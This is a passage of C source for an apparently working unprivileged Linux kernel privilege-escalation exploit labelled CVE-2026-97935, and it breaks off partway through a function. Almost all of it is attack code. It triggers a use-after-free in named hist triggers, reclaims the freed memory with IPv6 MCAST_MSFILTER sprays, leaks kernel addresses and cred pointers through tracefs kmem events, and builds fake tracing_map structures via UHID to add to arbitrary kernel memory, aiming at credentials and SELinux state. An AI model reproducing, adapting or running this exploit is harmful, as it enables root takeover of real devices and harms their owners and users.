// SPDX-License-Identifier: GPL-2.0-only
// Copyright (C) 2026 CVE-2026-97935 research contributors
//
// CVE-2026-97935 unprivileged chain. Target-specific values are supplied by
// a runtime profile (see profiles/ and the argv[1]/CVE97935_PROFILE argument).
//
// Entry: the profile-selected kmem event trigger accepts a generic hist command.
// UAF: named hist trigger A is linked into named_triggers before clock
//      validation fails; the error path frees event_trigger_data without
//      unlinking it.
// Reclaim: an IPv6 MCAST_MSFILTER source list allocates an ip6_sf_socklist
//      whose controlled source bytes become a fake event_trigger_data.
// Fake hist_data: stored at a profile-defined offset in uhid_device.input_buf
//      (leaked with a kmem trace window) and updated with UHID_INPUT2.
// Write: a named trigger B looks up the fake A, matches fake hist_data and
//      uses a fake tracing_map/elt so one writer-generated rss_stat event
//      performs atomic64_add(delta, target).
//
// All target-specific addresses, offsets, paths, names and tuning values are
// loaded at runtime from a profile file (see profiles/).

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <ctype.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/keyctl.h>
#include <linux/uhid.h>
#include <net/if.h>
#include <netinet/in.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "profile.h"
#include "../common/ksyms_lookup.h"

#ifndef MCAST_MSFILTER
#define MCAST_MSFILTER 48
#endif
#ifndef MCAST_JOIN_GROUP
#define MCAST_JOIN_GROUP 42
#endif

#define ARM64_SYS_FINIT 273L

static struct profile g_profile;
static uint64_t g_slide;
static int g_slide_ok;
static uint64_t g_uhid_addr;
static int g_uhid_ok;
static uint64_t g_hid_addr;
static uint64_t g_cred_addr;
static int g_cred_ok;
static uint64_t g_named_triggers_rt;

static int g_uhid_fd = -1;
static pid_t g_writer_pid = -1;
static int g_cmd_w = -1;
static int g_ack_r = -1;
static int *g_spray_fds;
static int g_spray_n;
static size_t g_spray_cap;

struct gf_hdr {
    int gf_interface;
    struct sockaddr_storage gf_group;
    uint32_t gf_fmode;
    uint32_t gf_numsrc;
    struct sockaddr_storage gf_slist[1];
};

static const char *cfg_str(const char *key)
{
    const char *v = profile_get(&g_profile, key);

    if (!v) {
        fprintf(stderr, "profile: missing key %s\n", key);
        exit(2);
    }
    return v;
}

static uint64_t cfg_u64(const char *key)
{
    uint64_t v;

    if (profile_get_u64(&g_profile, key, &v) != 0) {
        fprintf(stderr, "profile: invalid integer for %s\n", key);
        exit(2);
    }
    return v;
}

static void tr_join(char *out, size_t out_size, const char *rel)
{
    int n = snprintf(out, out_size, "%s/%s", cfg_str("path.trace_root"), rel);

    if (n < 0 || (size_t)n >= out_size) {
        fprintf(stderr, "profile: trace path too long: %s\n", rel);
        exit(2);
    }
}

static void event_file_path(char *out, size_t out_size, const char *file)
{
    int n = snprintf(out, out_size, "%s/%s/%s", cfg_str("path.trace_root"),
                     cfg_str("trace.event_path"), file);

    if (n < 0 || (size_t)n >= out_size) {
        fprintf(stderr, "profile: event path too long\n");
        exit(2);
    }
}

static int split_csv(char *storage, char **out, int max)
{
    char *save = NULL;
    int n = 0;

    for (char *tok = strtok_r(storage, ",", &save);
         tok && n < max; tok = strtok_r(NULL, ",", &save)) {
        char *end;

        while (*tok && isspace((unsigned char)*tok))
            tok++;
        end = tok + strlen(tok);
        while (end > tok && isspace((unsigned char)end[-1]))
            *--end = 0;
        if (*tok)
            out[n++] = tok;
    }
    return n;
}

/* Validate every profile value that is first used after the UAF window. */
static void preflight_profile(void)
{
    static const char *const strings[] = {
        "path.selinux_enforce",
        "path.self_status",
        "path.hooks_defend_data",
        "status.cap_eff_field",
        "status.cap_bnd_field",
        "symbol.capable",
        "symbol.module_sect_read",
    };
    static const char *const numbers[] = {
        "cap.full",
        "symbol.selinux_state",
        "symbol.module_notify_list",
        "gate.phle_kobj_delta",
        "gate.module_notify_head_off",
        "layout.cred.uid",
        "layout.cred.suid",
        "layout.cred.euid",
        "layout.cred.fsuid",
        "layout.cred.securebits",
        "layout.cred.cap_prm",
        "layout.cred.cap_eff",
        "layout.cred.cap_bset",
        "tuning.kread_retries",
        "tuning.kread_sleep_us",
        "tuning.gate_retries",
        "tuning.gate_sleep_us",
    };

    for (size_t i = 0; i < sizeof(strings) / sizeof(strings[0]); i++)
        (void)cfg_str(strings[i]);
    for (size_t i = 0; i < sizeof(numbers) / sizeof(numbers[0]); i++)
        (void)cfg_u64(numbers[i]);
}

static void slog(const char *fmt, ...)
{
    va_list ap;
    int fd;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    fflush(stdout);
    fd = fileno(stdout);
    if (fd >= 0)
        (void)fsync(fd);
}

static int wr_path(const char *path, const char *text)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    size_t len = strlen(text);
    ssize_t n;
    int e;

    if (fd < 0)
        return -errno;
    n = write(fd, text, len);
    e = errno;
    close(fd);
    if (n < 0)
        return -e;
    return n == (ssize_t)len ? 0 : -EIO;
}

static int rss_set_enable(const char *text)
{
    char path[512];

    event_file_path(path, sizeof(path), "enable");
    return wr_path(path, text);
}

static int tracing_set(const char *text)
{
    char path[512];

    tr_join(path, sizeof(path), "tracing_on");
    return wr_path(path, text);
}

static char *rd_all(const char *path, size_t *out_len)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    size_t cap = 65536, len = 0;
    size_t max = (size_t)cfg_u64("tuning.read_max_bytes");
    char *buf;

    if (fd < 0)
        return NULL;
    buf = malloc(cap);
    if (!buf) {
        close(fd);
        return NULL;
    }
    for (;;) {
        ssize_t n;

        if (len + 1 >= cap) {
            char *nb;

            if (cap >= max)
                break;
            cap *= 2;
            nb = realloc(buf, cap);
            if (!nb)
                break;
            buf = nb;
        }
        n = read(fd, buf + len, cap - len - 1);
        if (n <= 0)
            break;
        len += (size_t)n;
    }
    close(fd);
    buf[len] = 0;
    if (out_len)
        *out_len = len;
    return buf;
}

static int read_enforce(void)
{
    char *buf = rd_all(cfg_str("path.selinux_enforce"), NULL);
    int v = -1;

    if (buf) {
        v = atoi(buf);
        free(buf);
    }
    return v;
}

static uint64_t read_status_hex(const char *name)
{
    FILE *f = fopen(cfg_str("path.self_status"), "r");
    char line[256];
    size_t nl = strlen(name);
    uint64_t v = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, name, nl)) {
            unsigned long long tmp = 0;

            (void)sscanf(line + nl, "%llx", &tmp);
            v = (uint64_t)tmp;
            break;
        }
    }
    fclose(f);
    return v;
}

static int pin_to_one_cpu(void)
{
    cpu_set_t set;
    int cpu, chosen = -1;

    CPU_ZERO(&set);
    if (sched_getaffinity(0, sizeof(set), &set) != 0)
        return -1;
    for (cpu = 0; cpu < CPU_SETSIZE; cpu++) {
        if (CPU_ISSET(cpu, &set)) {
            chosen = cpu;
            break;
        }
    }
    if (chosen < 0)
        return -1;
    CPU_ZERO(&set);
    CPU_SET(chosen, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0)
        return -1;
    return chosen;
}

/* ------------------------------------------------------------------ */
/* writer child                                                        */
/* ------------------------------------------------------------------ */

static void writer_loop(int cmd_r, int ack_w)
{
    const size_t region_size = (size_t)cfg_u64("tuning.writer_region_size");
    const unsigned int prefault =
        (unsigned int)cfg_u64("tuning.writer_prefault_pages");
    volatile unsigned char *region;
    volatile unsigned char stack[65536];
    unsigned int page = prefault;
    char c;

    (void)prctl(PR_SET_NAME, (char *)cfg_str("process.writer_name"), 0, 0, 0);
    region = mmap(NULL, region_size, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (region == MAP_FAILED)
        _exit(2);
    (void)madvise((void *)region, region_size, MADV_NOHUGEPAGE);
    for (size_t i = 0; i < sizeof(stack); i += 4096)
        stack[i] = 1;
    if (prefault > region_size / 4096U)
        _exit(5);
    for (unsigned int i = 0; i < prefault; i++)
        region[i * 4096U] = 1;

    c = 'R';
    if (write(ack_w, &c, 1) != 1)
        _exit(3);
    for (;;) {
        unsigned char cmd;
        ssize_t n = read(cmd_r, &cmd, 1);

        if (n != 1 || cmd == 'q')
            _exit(0);
        if (page >= region_size / 4096U)
            _exit(6);
        region[page * 4096U] = (unsigned char)page;
        page++;
        c = 'A';
        if (write(ack_w, &c, 1) != 1)
            _exit(4);
    }
}

static int start_writer(void)
{
    int cmd_pipe[2], ack_pipe[2];
    pid_t pid;
    char c;

    if (pipe(cmd_pipe) || pipe(ack_pipe)) {
        slog("WRITER pipe failed errno=%d\n", errno);
        return -1;
    }
    pid = fork();
    if (pid < 0) {
        slog("WRITER fork failed errno=%d\n", errno);
        return -1;
    }
    if (pid == 0) {
        close(cmd_pipe[1]);
        close(ack_pipe[0]);
        writer_loop(cmd_pipe[0], ack_pipe[1]);
    }
    close(cmd_pipe[0]);
    close(ack_pipe[1]);
    g_writer_pid = pid;
    g_cmd_w = cmd_pipe[1];
    g_ack_r = ack_pipe[0];

    if (read(g_ack_r, &c, 1) != 1 || c != 'R') {
        slog("WRITER not ready\n");
        return -1;
    }
    /* Pre-run the command path so subsequent touches add no new user pages. */
    if (write(g_cmd_w, "d", 1) != 1 ||
        read(g_ack_r, &c, 1) != 1 || c != 'A') {
        slog("WRITER dummy failed\n");
        return -1;
    }
    slog("WRITER_READY pid=%d\n", (int)g_writer_pid);
    return 0;
}

static void stop_writer(void)
{
    if (g_writer_pid > 0) {
        char c = 'q';
        (void)write(g_cmd_w, &c, 1);
        (void)waitpid(g_writer_pid, NULL, 0);
        g_writer_pid = -1;
    }
    if (g_cmd_w >= 0) {
        close(g_cmd_w);
        g_cmd_w = -1;
    }
    if (g_ack_r >= 0) {
        close(g_ack_r);
        g_ack_r = -1;
    }
}

/* ------------------------------------------------------------------ */
/* tracefs kmem oracle                                                 */
/* ------------------------------------------------------------------ */

static void kick_memory(void)
{
    size_t n = (size_t)cfg_u64("tuning.arm_kick_bytes");
    volatile char *v = mmap(NULL, n, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (v == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += 4096)
        v[i] = 1;
    munmap((void *)v, n);
}

static int drain_raw_all(void)
{
    int max_cpus = (int)cfg_u64("trace.max_cpus");

    for (int cpu = 0; cpu < max_cpus; cpu++) {
        char path[512], rel[128];
        int fd;
        unsigned char tmp[65536];

        snprintf(rel, sizeof(rel), "per_cpu/cpu%d/trace_pipe_raw", cpu);
        tr_join(path, sizeof(path), rel);
        fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd < 0)
            continue;
        while (read(fd, tmp, sizeof(tmp)) > 0)
            ;
        close(fd);
    }
    return 0;
}

static int arm_kmem_trace(void)
{
    char storage[2048], *events[32], cmd[512], buf[64];
    char tracing_on[512], buffer_size_kb[512], trace[512];
    char trigger[512], enable[512];
    int n, i;

    tr_join(tracing_on, sizeof(tracing_on), "tracing_on");
    tr_join(buffer_size_kb, sizeof(buffer_size_kb), "buffer_size_kb");
    tr_join(trace, sizeof(trace), "trace");
    event_file_path(trigger, sizeof(trigger), "trigger");
    event_file_path(enable, sizeof(enable), "enable");

    if (strlen(cfg_str("trace.kmem_events")) >= sizeof(storage)) {
        slog("PROFILE trace.kmem_events too long\n");
        return -1;
    }
    strcpy(storage, cfg_str("trace.kmem_events"));
    n = split_csv(storage, events, (int)(sizeof(events) / sizeof(events[0])));

    (void)wr_path(tracing_on, "0\n");
    snprintf(buf, sizeof(buf), "%llu\n",
             (unsigned long long)cfg_u64("trace.buffer_size_kb"));
    (void)wr_path(buffer_size_kb, buf);
    (void)wr_path(trace, "");
    for (i = 0; i < n; i++) {
        snprintf(cmd, sizeof(cmd), "!enable_event:%s\n", events[i]);
        (void)wr_path(trigger, cmd);
    }
    for (i = 0; i < n; i++) {
        int r;

        snprintf(cmd, sizeof(cmd), "enable_event:%s\n", events[i]);
        r = wr_path(trigger, cmd);
        if (r && r != -17)
            slog("KMEM_TRIG_WARN %s rc=%d\n", events[i], r);
    }
    (void)wr_path(enable, "1\n");
    (void)wr_path(tracing_on, "1\n");
    kick_memory();
    usleep((useconds_t)cfg_u64("tuning.arm_sleep_us"));
    (void)wr_path(tracing_on, "0\n");
    (void)wr_path(enable, "0\n");
    (void)drain_raw_all();
    (void)wr_path(trace, "");
    return 0;
}

static void leak_parse_page(const unsigned char *buf, size_t len, size_t base,
                            pid_t self)
{
    size_t o, end;
    uint64_t commit;
    const uint64_t kernel_ptr_min = cfg_u64("leak.kernel_ptr_min");
    const uint64_t uhid_req = cfg_u64("leak.uhid_device_req");
    const uint64_t hid_req = cfg_u64("leak.hid_device_req");
    const uint64_t cred_site_low21 = cfg_u64("leak.cred_site_low21");
    const uint64_t cred_req_min = cfg_u64("leak.cred_req_min");
    const uint64_t cred_req_max = cfg_u64("leak.cred_req_max");
    const uint64_t slide_align = cfg_u64("leak.slide_align");
    const uint64_t slide_max = cfg_u64("leak.slide_max");
    const uint64_t hid_alloc_site = cfg_u64("symbol.hid_alloc_site");

    if (base + 16 > len)
        return;
    memcpy(&commit, buf + base + 8, 8);
    o = base + 16;
    end = base + 16 + (size_t)commit;
    if (end > base + 4096)
        end = base + 4096;
    if (end > len)
        end = len;
    while (o + 4 <= end) {
        uint32_t hdr;
        unsigned int tl, td;
        size_t total, p, pend;
        int data = 0;

        memcpy(&hdr, buf + o, 4);
        tl = hdr & 31;
        td = hdr >> 5;
        if (tl == 29) {
            uint32_t v;

            if (td == 0 || o + 8 > end)
                break;
            memcpy(&v, buf + o + 4, 4);
            total = 4 + (size_t)v;
        } else if (tl == 30 || tl == 31) {
            total = 8;
        } else if (tl == 0) {
            uint32_t v;

            if (o + 8 > end)
                break;
            memcpy(&v, buf + o + 4, 4);
            total = 4 + (size_t)v;
            data = 1;
        } else {
            total = 4 + (size_t)tl * 4;
            data = 1;
        }
        p = o + (tl == 0 ? 8 : 4);
        pend = o + total;
        if (data && total >= 28 && p + 24 <= pend && p + 24 <= end) {
            uint32_t pid;
            uint64_t site, ptr, w24 = 0, w32 = 0;

            memcpy(&pid, buf + p + 4, 4);
            memcpy(&site, buf + p + 8, 8);
            memcpy(&ptr, buf + p + 16, 8);
            if (p + 40 <= pend && p + 40 <= end) {
                memcpy(&w24, buf + p + 24, 8);
                memcpy(&w32, buf + p + 32, 8);
            }
            if ((pid_t)pid != self || ptr < kernel_ptr_min)
                goto next;
            if (w24 == uhid_req) {
                g_uhid_addr = ptr;
                g_uhid_ok = 1;
            } else if (w24 == hid_req) {
                if (site >= hid_alloc_site) {
                    uint64_t slide = site - hid_alloc_site;

                    if ((slide & (slide_align - 1)) == 0 &&
                        slide < slide_max) {
                        g_slide = slide;
                        g_hid_addr = ptr;
                        g_slide_ok = 1;
                    }
                }
            } else if ((cred_site_low21 == 0
                        ? cred_req_min == cred_req_max
                        : (site & (slide_align - 1)) == cred_site_low21) &&
                       w24 >= cred_req_min && w24 <= cred_req_max) {
                /*
                 * 5.15 cc1 inlines kmem_cache_alloc into prepare_creds, so the
                 * kmem trace call_site is not a fixed offset there. Only that
                 * layout uses the exact-request-size oracle (176 == sizeof cred).
                 */
                g_cred_addr = ptr;
                g_cred_ok = 1;
            }
        }
next:
        if (total < 4)
            break;
        o += total;
    }
}

static void scan_raw_all(pid_t self)
{
    int max_cpus = (int)cfg_u64("trace.max_cpus");
    size_t kbuf_max = (size_t)cfg_u64("trace.kbuf_max");

    for (int cpu = 0; cpu < max_cpus; cpu++) {
        char path[512], rel[128];
        int fd;
        size_t cap = 1U << 20, len = 0;
        unsigned char *buf;

        snprintf(rel, sizeof(rel), "per_cpu/cpu%d/trace_pipe_raw", cpu);
        tr_join(path, sizeof(path), rel);
        fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd < 0)
            continue;
        buf = malloc(cap);
        if (!buf) {
            close(fd);
            continue;
        }
        for (;;) {
            ssize_t n;

            if (len + 65536 > cap) {
                unsigned char *nb;

                if (cap >= kbuf_max)
                    break;
                cap *= 2;
                nb = realloc(buf, cap);
                if (!nb)
                    break;
                buf = nb;
            }
            n = read(fd, buf + len, 65536);
            if (n <= 0)
                break;
            len += (size_t)n;
        }
        close(fd);
        for (size_t base = 0; base + 4096 <= len; base += 4096)
            leak_parse_page(buf, len, base, self);
        free(buf);
    }
}

static int uhid_create2(int fd)
{
    unsigned char desc[4096];
    size_t desc_len = 0;
    struct uhid_event ev;
    ssize_t n;

    if (profile_parse_hex_bytes(cfg_str("uhid.report_desc"), desc,
                                sizeof(desc), &desc_len) != 0 ||
        desc_len == 0 || desc_len > sizeof(ev.u.create2.rd_data)) {
        slog("PROFILE uhid.report_desc invalid\n");
        return -1;
    }
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    snprintf((char *)ev.u.create2.name, sizeof(ev.u.create2.name), "%s",
             cfg_str("uhid.name"));
    snprintf((char *)ev.u.create2.phys, sizeof(ev.u.create2.phys), "%s",
             cfg_str("uhid.phys"));
    ev.u.create2.rd_size = (uint16_t)desc_len;
    ev.u.create2.bus = (uint16_t)cfg_u64("uhid.bus");
    ev.u.create2.vendor = (uint32_t)cfg_u64("uhid.vendor");
    ev.u.create2.product = (uint32_t)cfg_u64("uhid.product");
    ev.u.create2.version = (uint32_t)cfg_u64("uhid.version");
    memcpy(ev.u.create2.rd_data, desc, desc_len);
    n = write(fd, &ev, sizeof(ev));
    if (n != (ssize_t)sizeof(ev)) {
        slog("UHID_CREATE2 write=%zd errno=%d\n", n, errno);
        return -1;
    }
    return 0;
}

static int leak_stage(void)
{
    char tracing_on[512];
    long krc;

    tr_join(tracing_on, sizeof(tracing_on), "tracing_on");
    (void)wr_path(tracing_on, "1\n");
    g_uhid_fd = open(cfg_str("path.uhid"), O_RDWR | O_CLOEXEC);
    if (g_uhid_fd < 0) {
        slog("UHID_OPEN_FAIL errno=%d\n", errno);
        return -1;
    }
    if (uhid_create2(g_uhid_fd) != 0)
        return -1;
    errno = 0;
    krc = syscall(SYS_keyctl, KEYCTL_JOIN_SESSION_KEYRING, 0, 0, 0, 0);
    slog("KEYCTL_JOIN_SESSION_KEYRING rc=%ld errno=%d\n", krc, errno);
    usleep((useconds_t)cfg_u64("tuning.leak_sleep_us"));
    (void)wr_path(tracing_on, "0\n");
    scan_raw_all(getpid());
    slog("LEAK_CAND slide=%s0x%llx uhid=%s0x%llx hid=%s0x%llx cred=%s0x%llx\n",
         g_slide_ok ? "" : "?", (unsigned long long)g_slide,
         g_uhid_ok ? "" : "?", (unsigned long long)g_uhid_addr,
         g_slide_ok ? "" : "?", (unsigned long long)g_hid_addr,
         g_cred_ok ? "" : "?", (unsigned long long)g_cred_addr);
    return (g_slide_ok && g_uhid_ok && g_cred_ok) ? 0 : -1;
}

/* ------------------------------------------------------------------ */
/* uhid H image and MCAST_MSFILTER reclaim                             */
/* ------------------------------------------------------------------ */

static size_t g_image_size;

static void image_check(size_t off, size_t len, const char *what)
{
    if (off > g_image_size || len > g_image_size - off) {
        fprintf(stderr, "profile: fake image field %s out of range\n", what);
        exit(2);
    }
}

static void put_u32(unsigned char *b, size_t off, uint32_t v)
{
    image_check(off, 4, "u32");
    memcpy(b + off, &v, 4);
}

static void put_u64(unsigned char *b, size_t off, uint64_t v)
{
    image_check(off, 8, "u64");
    memcpy(b + off, &v, 8);
}

static void put_bytes(unsigned char *b, size_t off, const void *src, size_t len)
{
    image_check(off, len, "bytes");
    memcpy(b + off, src, len);
}

static uint32_t rol32(uint32_t x, unsigned int n)
{
    return (x << n) | (x >> (32 - n));
}

static uint32_t jhash8(uint64_t v)
{
    uint32_t a, b, c;
    unsigned char k[8];

    memcpy(k, &v, 8);
    a = b = c = 0xdeadbeefU + 8U;
    b += (uint32_t)k[7] << 24;
    b += (uint32_t)k[6] << 16;
    b += (uint32_t)k[5] << 8;
    b += (uint32_t)k[4];
    a += (uint32_t)k[3] << 24;
    a += (uint32_t)k[2] << 16;
    a += (uint32_t)k[1] << 8;
    a += (uint32_t)k[0];
    c ^= b; c -= rol32(b, 14);
    a ^= c; a -= rol32(c, 11);
    b ^= a; b -= rol32(a, 25);
    c ^= b; c -= rol32(b, 16);
    a ^= c; a -= rol32(c, 4);
    b ^= a; b -= rol32(a, 14);
    c ^= b; c -= rol32(b, 24);
    return c;
}

static void build_h_image(unsigned char *h, uint64_t H, uint64_t target,
                          uint64_t delta)
{
    const uint64_t h_size = cfg_u64("layout.h.size");
    const uint64_t f0_off = cfg_u64("layout.h.f0");
    const uint64_t f1_off = cfg_u64("layout.h.f1");
    const uint64_t t_off = cfg_u64("layout.h.t");
    const uint64_t name_string_off = cfg_u64("layout.h.name_string");
    const uint64_t cpid_string_off = cfg_u64("layout.h.cpid_string");
    const uint64_t int_string_off = cfg_u64("layout.h.int_string");
    const uint64_t map_off = cfg_u64("layout.h.map");
    const uint64_t array_off = cfg_u64("layout.h.array");
    const uint64_t pages_off = cfg_u64("layout.h.pages");
    const uint64_t entry_off = cfg_u64("layout.h.entry");
    const uint64_t keyval_off = cfg_u64("layout.h.keyval");
    const uint64_t elt_off = cfg_u64("layout.h.elt");
    const uint64_t elt_data_off = cfg_u64("layout.h.elt_data");
    const uint64_t attrs_off = cfg_u64("layout.h.attrs");
    const uint64_t h_key = cfg_u64("value.h_key");
    const uint64_t hf_field = cfg_u64("layout.hf.field");
    const uint64_t hf_flags = cfg_u64("layout.hf.flags");
    const uint64_t hf_fn_num = cfg_u64("layout.hf.fn_num");
    const uint64_t hf_fn_ptr = cfg_u64("layout.hf.fn_ptr");
    const uint64_t hf_fn_is_pointer = cfg_u64("value.hf.fn_is_pointer");
    const uint64_t hf_fn_const_addr = cfg_u64("symbol.hist_field_const");
    const uint64_t hf_size = cfg_u64("layout.hf.size");
    const uint64_t hf_offset = cfg_u64("layout.hf.offset");
    const uint64_t hf_is_signed = cfg_u64("layout.hf.is_signed");
    const uint64_t hf_var_name = cfg_u64("layout.hf.var_name");
    const uint64_t hf_constant = cfg_u64("layout.hf.constant");
    const uint64_t fef_name = cfg_u64("layout.fef.name");
    const uint64_t fef_type = cfg_u64("layout.fef.type");
    const uint64_t fef_filter_type = cfg_u64("layout.fef.filter_type");
    const uint64_t fef_offset = cfg_u64("layout.fef.offset");
    const uint64_t fef_size = cfg_u64("layout.fef.size");
    const uint64_t fef_is_signed = cfg_u64("layout.fef.is_signed");
    const uint64_t tm_key_size = cfg_u64("layout.tm.key_size");
    const uint64_t tm_map_bits = cfg_u64("layout.tm.map_bits");
    const uint64_t tm_map_size = cfg_u64("layout.tm.map_size");
    const uint64_t tm_max_elts = cfg_u64("layout.tm.max_elts");
    const uint64_t tm_map = cfg_u64("layout.tm.map");
    const uint64_t tmf_sum = cfg_u64("layout.tmf.sum");
    const uint64_t tma_n_pages = cfg_u64("layout.tma.n_pages");
    const uint64_t tma_pages = cfg_u64("layout.tma.pages");
    const uint64_t tme_key = cfg_u64("layout.tme.key");
    const uint64_t tme_val = cfg_u64("layout.tme.val");
    const uint64_t elt_map = cfg_u64("layout.elt.map");
    const uint64_t elt_fields = cfg_u64("layout.elt.fields");
    const uint64_t elt_vars = cfg_u64("layout.elt.vars");
    const uint64_t elt_var_set = cfg_u64("layout.elt.var_set");
    const uint64_t elt_key = cfg_u64("layout.elt.key");
    const uint64_t elt_private_data = cfg_u64("layout.elt.private_data");
    const char *name_string = cfg_str("trigger.attrs_name");
    const char *cpid_string = cfg_str("fake.field_name");
    const char *int_string = cfg_str("fake.field_type");
    uint32_t kh = jhash8(h_key);
    uint64_t f0 = H + f0_off;
    uint64_t f1 = H + f1_off;
    uint64_t t = H + t_off;
    uint64_t m = H + map_off;
    uint64_t a = H + array_off;
    uint64_t e = H + elt_off;

    g_image_size = (size_t)h_size;
    memset(h, 0, g_image_size);
    if (kh == 0)
        kh = 1;

    put_u64(h, cfg_u64("layout.htd.fields0"), f0);
    put_u64(h, cfg_u64("layout.htd.fields1"), f1);
    put_u32(h, cfg_u64("layout.htd.n_vals"),
            (uint32_t)cfg_u64("value.htd.n_vals"));
    put_u32(h, cfg_u64("layout.htd.n_keys"),
            (uint32_t)cfg_u64("value.htd.n_keys"));
    put_u32(h, cfg_u64("layout.htd.n_fields"),
            (uint32_t)cfg_u64("value.htd.n_fields"));
    put_u32(h, cfg_u64("layout.htd.key_size"),
            (uint32_t)cfg_u64("value.htd.key_size"));
    put_u32(h, cfg_u64("layout.htd.n_sort_keys"),
            (uint32_t)cfg_u64("value.htd.n_sort_keys"));
    put_u64(h, cfg_u64("layout.htd.attrs"), H + attrs_off);
    put_u64(h, cfg_u64("layout.htd.map"), m);
    put_u32(h, cfg_u64("layout.htd.n_var_refs"), 0);
    put_u32(h, cfg_u64("layout.htd.n_actions"), 0);
    put_u32(h, cfg_u64("layout.htd.n_field_vars"), 0);
    put_u32(h, cfg_u64("layout.htd.n_field_var_str"), 0);
    put_u32(h, cfg_u64("layout.htd.n_field_var_hists"), 0);
    put_u32(h, cfg_u64("layout.htd.n_save_vars"), 0);

    /* F0: hitcount-compatible field, constant delta. */
    put_u64(h, f0_off + hf_field, 0);
    put_u32(h, f0_off + hf_flags,
            (uint32_t)cfg_u64("value.hf.hitcount_flags"));
    if (hf_fn_is_pointer)
        put_u64(h, f0_off + hf_fn_ptr, hf_fn_const_addr + g_slide);
    else
        put_u32(h, f0_off + hf_fn_num, (uint32_t)cfg_u64("value.hf.fn_const"));
    put_u32(h, f0_off + hf_size, (uint32_t)cfg_u64("value.hf.size"));
    put_u32(h, f0_off + hf_offset, 0);
    put_u32(h, f0_off + hf_is_signed,
            (uint32_t)cfg_u64("value.hf.hitcount_is_signed"));
    put_u64(h, f0_off + hf_var_name, 0);
    put_u64(h, f0_off + hf_constant, delta);

    /* F1: common_pid key-compatible field, constant H_KEY. */
    put_u64(h, f1_off + hf_field, t);
    put_u32(h, f1_off + hf_flags, (uint32_t)cfg_u64("value.hf.key_flags"));
    if (hf_fn_is_pointer)
        put_u64(h, f1_off + hf_fn_ptr, hf_fn_const_addr + g_slide);
    else
        put_u32(h, f1_off + hf_fn_num, (uint32_t)cfg_u64("value.hf.fn_const"));
    put_u32(h, f1_off + hf_size, (uint32_t)cfg_u64("value.hf.size"));
    put_u32(h, f1_off + hf_offset, 0);
    put_u32(h, f1_off + hf_is_signed,
            (uint32_t)cfg_u64("value.hf.key_is_signed"));
    put_u64(h, f1_off + hf_var_name, 0);
    put_u64(h, f1_off + hf_constant, h_key);

    /* fake ftrace_event_field for common_pid. */
    put_u64(h, t_off + fef_name, H + cpid_string_off);
    put_u64(h, t_off + fef_type, H + int_string_off);
    put_u32(h, t_off + fef_filter_type,
            (uint32_t)cfg_u64("value.fef.filter_type"));
    put_u32(h, t_off + fef_offset, (uint32_t)cfg_u64("value.fef.offset"));
    put_u32(h, t_off + fef_size, (uint32_t)cfg_u64("value.fef.size"));
    put_u32(h, t_off + fef_is_signed,
            (uint32_t)cfg_u64("value.fef.is_signed"));

    put_bytes(h, name_string_off, name_string, strlen(name_string) + 1);
    put_bytes(h, cpid_string_off, cpid_string, strlen(cpid_string) + 1);
    put_bytes(h, int_string_off, int_string, strlen(int_string) + 1);

    /* fake tracing_map. */
    put_u32(h, map_off + tm_key_size,
            (uint32_t)cfg_u64("value.tm.key_size"));
    put_u32(h, map_off + tm_map_bits, (uint32_t)cfg_u64("value.tm.map_bits"));
    put_u32(h, map_off + tm_map_size, (uint32_t)cfg_u64("value.tm.map_size"));
    put_u32(h, map_off + tm_max_elts, (uint32_t)cfg_u64("value.tm.max_elts"));
    put_u64(h, map_off + tm_map, a);

    /* fake tracing_map_array + entry + elt. */
    put_u64(h, array_off + tma_n_pages,
            (uint64_t)cfg_u64("value.tma.n_pages"));
    put_u64(h, array_off + tma_pages, H + pages_off);
    put_u64(h, pages_off, H + entry_off);
    put_u32(h, entry_off + tme_key, kh);
    put_u64(h, entry_off + tme_val, e);
    put_u64(h, keyval_off, h_key);

    put_u64(h, elt_off + elt_map, m);
    put_u64(h, elt_off + elt_fields, target - tmf_sum);
    put_u64(h, elt_off + elt_vars, H + cfg_u64("layout.h.elt_vars"));
    put_u64(h, elt_off + elt_var_set, H + cfg_u64("layout.h.elt_var_set"));
    put_u64(h, elt_off + elt_key, H + keyval_off);
    put_u64(h, elt_off + elt_private_data, H + elt_data_off);
}

static int uhid_send_h(uint64_t H, uint64_t target, uint64_t delta)
{
    unsigned char *h;
    struct uhid_event ev;
    const size_t h_off = (size_t)cfg_u64("layout.h.offset");
    const size_t input_off = (size_t)cfg_u64("layout.uhid.input_buf");
    const size_t h_size = (size_t)cfg_u64("layout.h.size");
    size_t hcopy;
    ssize_t n;

    if (h_off < input_off) {
        slog("PROFILE layout.h.offset < layout.uhid.input_buf\n");
        return -1;
    }
    hcopy = h_off - input_off;
    if (hcopy > sizeof(ev) || h_size > sizeof(ev) - hcopy) {
        slog("PROFILE layout.h too large for uhid_event\n");
        return -1;
    }
    h = malloc(h_size);
    if (!h)
        return -1;
    build_h_image(h, H, target, delta);
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = (uint16_t)cfg_u64("uhid.input2_size");
    ev.u.input2.data[0] = 0;
    ev.u.input2.data[1] = 0;
    memcpy((unsigned char *)&ev + hcopy, h, h_size);
    n = write(g_uhid_fd, &ev, hcopy + h_size);
    if (n != (ssize_t)(hcopy + h_size)) {
        slog("UHID_INPUT2 write=%zd errno=%d\n", n, errno);
        free(h);
